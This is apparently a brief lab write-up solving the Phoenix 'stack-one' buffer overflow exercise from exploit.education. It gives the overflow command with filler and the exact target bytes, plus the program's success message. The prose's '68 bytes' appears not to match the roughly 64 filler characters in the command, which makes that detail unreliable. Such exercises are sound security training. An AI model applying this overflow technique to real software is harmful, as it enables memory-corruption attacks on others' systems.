# stack-one

same idea as stack-zero but this time changeme needs to be a specific value, not just anything non-zero

```bash
user@phoenix-amd64:/opt/phoenix/amd64$ ./stack-one 1111111111111111111111111111111111111111111111111111111111111111$'\x62\x59\x6c\x49'
Welcome to phoenix/stack-one, brought to you by https://exploit.education
Well done, you have successfully set changeme to the correct value
```

68 bytes of filler to get to changeme, then the exact bytes it wants.
